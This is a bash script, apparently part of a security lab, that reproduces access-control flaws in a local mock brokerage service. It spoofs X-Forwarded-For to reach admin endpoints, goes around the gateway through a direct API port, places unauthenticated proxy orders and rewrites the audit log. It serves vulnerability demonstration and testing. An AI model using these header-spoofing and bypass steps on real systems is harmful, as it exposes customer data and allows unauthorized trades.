#!/usr/bin/env bash
# 脆弱構成（main）で、限定された環境からだけ使うはずの管理機能が外部から使える構造を再現する。
# 127.0.0.1 の自分のラボだけを相手にする。第三者のシステムには絶対に実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21880}"
DIRECT_PORT="${LAB_DIRECT_PORT:-21881}"
BASE_URL="http://127.0.0.1:${PORT}"
DIRECT_URL="http://127.0.0.1:${DIRECT_PORT}"
SERVICE_ID="jusnity-brokerage-ops-lab"
SPOOF_IP="10.20.0.5"
ORDER_BODY='{"account_no":"DEMO-AC-0001","symbol":"DEMO1002","side":"buy","quantity":100}'

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_brokerage -v ON_ERROR_STOP=1 -t -A -c "$1"
}

expect_int() {
  if ! [[ "$2" =~ ^[0-9]+$ ]]; then
    echo "ERROR: $1 is not an integer (got '$2')" >&2
    exit 1
  fi
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-brokerage-ops-lab" and d.get("customers_seeded")==5 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_orders="$(psql_q "SELECT count(*) FROM lab_orders;")"
pre_logs="$(psql_q "SELECT count(*) FROM ops_audit_logs;")"
expect_int pre_orders "$pre_orders"
expect_int pre_logs "$pre_logs"

echo "=== [1] Public entry: /ops/ looks restricted, but a self-declared X-Forwarded-For is trusted ==="
plain_code="$(curl -s -o "$TMP_DIR/plain.txt" -w '%{http_code}' -m 5 "${BASE_URL}/ops/customers")"
if [[ "$plain_code" != "403" ]]; then
  echo "FAIL: expected the gateway to return 403 for /ops/customers without spoofed header, got ${plain_code}" >&2
  exit 1
fi
curl -fsS -m 5 -H "X-Forwarded-For: ${SPOOF_IP}" "${BASE_URL}/ops/customers" > "$TMP_DIR/spoof_customers.json"
curl -fsS -m 5 -H "X-Forwarded-For: ${SPOOF_IP}" -H "Content-Type: application/json" \
  -d "$ORDER_BODY" "${BASE_URL}/ops/orders" > "$TMP_DIR/spoof_order.json"
curl -fsS -m 5 -H "Authorization: Bearer tok_cust_yamada" "${BASE_URL}/api/me/portfolio" > "$TMP_DIR/portfolio.json"

python3 - "$TMP_DIR/spoof_customers.json" "$TMP_DIR/spoof_order.json" "$TMP_DIR/portfolio.json" <<'PY'
import json, pathlib, sys

cust = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
order = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
pf = json.loads(pathlib.Path(sys.argv[3]).read_text(encoding="utf-8"))

rows = cust.get("customers") or []
if cust.get("count") != 5 or len(rows) != 5:
    sys.exit(f"FAIL: expected 5 customers via spoofed header, got count={cust.get('count')}")
first = rows[0]
if first.get("full_name") != "山田 太郎" or first.get("email") != "taro.yamada@example.invalid" or first.get("phone") != "090-0000-0011":
    sys.exit(f"FAIL: unexpected customer row {first}")
if order.get("placed_by") != "ops" or not isinstance(order.get("order_id"), int):
    sys.exit(f"FAIL: unexpected proxy order response {order}")
mine = [o for o in pf.get("orders", []) if o.get("order_id") == order["order_id"]]
if pf.get("account_no") != "DEMO-AC-0001" or len(mine) != 1 or mine[0].get("placed_by") != "ops":
    sys.exit(f"FAIL: proxy order {order['order_id']} not visible in customer's portfolio: {pf}")
print(f"REPRODUCED [1]: X-Forwarded-For: 10.20.0.5 opened /ops/ from the public entry "
      f"(customers={len(rows)} incl. name/email/phone, unintended order_id={order['order_id']} on DEMO-AC-0001).")
PY

mid_orders="$(psql_q "SELECT count(*) FROM lab_orders;")"
expect_int mid_orders "$mid_orders"
if [[ "$mid_orders" -ne $((pre_orders + 1)) ]]; then
  echo "FAIL: expected exactly one new order after [1] (pre=${pre_orders}, now=${mid_orders})" >&2
  exit 1
fi

echo "=== [2] Bypass route: API direct port ${DIRECT_PORT} skips the gateway entirely ==="
direct_ready="$(curl -fsS -m 3 "${DIRECT_URL}/ready" || true)"
if ! echo "$direct_ready" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-brokerage-ops-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct port ${DIRECT_PORT} to serve ${SERVICE_ID}" >&2
  exit 1
fi
curl -fsS -m 5 "${DIRECT_URL}/ops/customers" > "$TMP_DIR/direct_customers.json"
python3 - "$TMP_DIR/direct_customers.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if d.get("count") != 5 or "佐藤 花子" not in json.dumps(d, ensure_ascii=False):
    sys.exit(f"FAIL: expected 5 customers via direct port, got {d.get('count')}")
print("REPRODUCED [2]: direct API port returned all 5 customers with no header at all.")
PY

echo "=== [3] Admin functions themselves check nobody (from the ops console) ==="
docker compose exec -T ops_console python3 - <<'PY'
import json, sys, urllib.error, urllib.request

BASE = "http://api:8000"
BODY = json.dumps({"account_no": "DEMO-AC-0003", "symbol": "DEMO1003", "side": "sell", "quantity": 10}).encode()

def call(method, path, token=None, body=None):
    req = urllib.request.Request(BASE + path, method=method, data=body)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

st1, b1 = call("GET", "/ops/customers")
st2, b2 = call("POST", "/ops/orders", None, BODY)
st3, b3 = call("POST", "/ops/orders", "tok_ops_viewer", BODY)
if st1 != 200 or b1.get("count") != 5:
    sys.exit(f"FAIL: expected unauthenticated customer lookup to succeed, got {st1}")
if st2 != 200 or b2.get("placed_by") != "ops":
    sys.exit(f"FAIL: expected unauthenticated proxy order to succeed, got {st2} {b2}")
if st3 != 200 or b3.get("placed_by") != "ops":
    sys.exit(f"FAIL: expected viewer-role proxy order to succeed, got {st3} {b3}")
print("REPRODUCED [3]: no token and a read-only viewer token could both place proxy orders (no operator auth / least privilege).")
PY

post_orders="$(psql_q "SELECT count(*) FROM lab_orders;")"
expect_int post_orders "$post_orders"
if [[ "$post_orders" -ne $((pre_orders + 3)) ]]; then
  echo "FAIL: expected exactly three new orders in total (pre=${pre_orders}, now=${post_orders})" >&2
  exit 1
fi

echo "=== [4] Operation records: nothing is logged and the app role can rewrite the log ==="
post_logs="$(psql_q "SELECT count(*) FROM ops_audit_logs;")"
expect_int post_logs "$post_logs"
if [[ "$post_logs" -ne "$pre_logs" ]]; then
  echo "FAIL: expected no new ops_audit_logs rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
docker compose exec -T api python3 - <<'PY'
import os, sys, psycopg

with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    is_super = conn.execute("SELECT usesuper FROM pg_user WHERE usename = current_user").fetchone()[0]
    if is_super is not True:
        sys.exit(f"FAIL: expected lab_app to be SUPERUSER on vulnerable main, got {is_super}")
    conn.execute("INSERT INTO ops_audit_logs (action, target_ref, decision) VALUES ('probe', 'probe', 'probe')")
    upd = conn.execute("UPDATE ops_audit_logs SET decision = 'rewritten'").rowcount
    dele = conn.execute("DELETE FROM ops_audit_logs").rowcount
    conn.rollback()
    if upd < 1 or dele < 1:
        sys.exit(f"FAIL: expected UPDATE/DELETE on ops_audit_logs to succeed, got update={upd} delete={dele}")
print("REPRODUCED [4]: 0 new audit rows, and lab_app (SUPERUSER) could UPDATE/DELETE ops_audit_logs (rolled back).")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
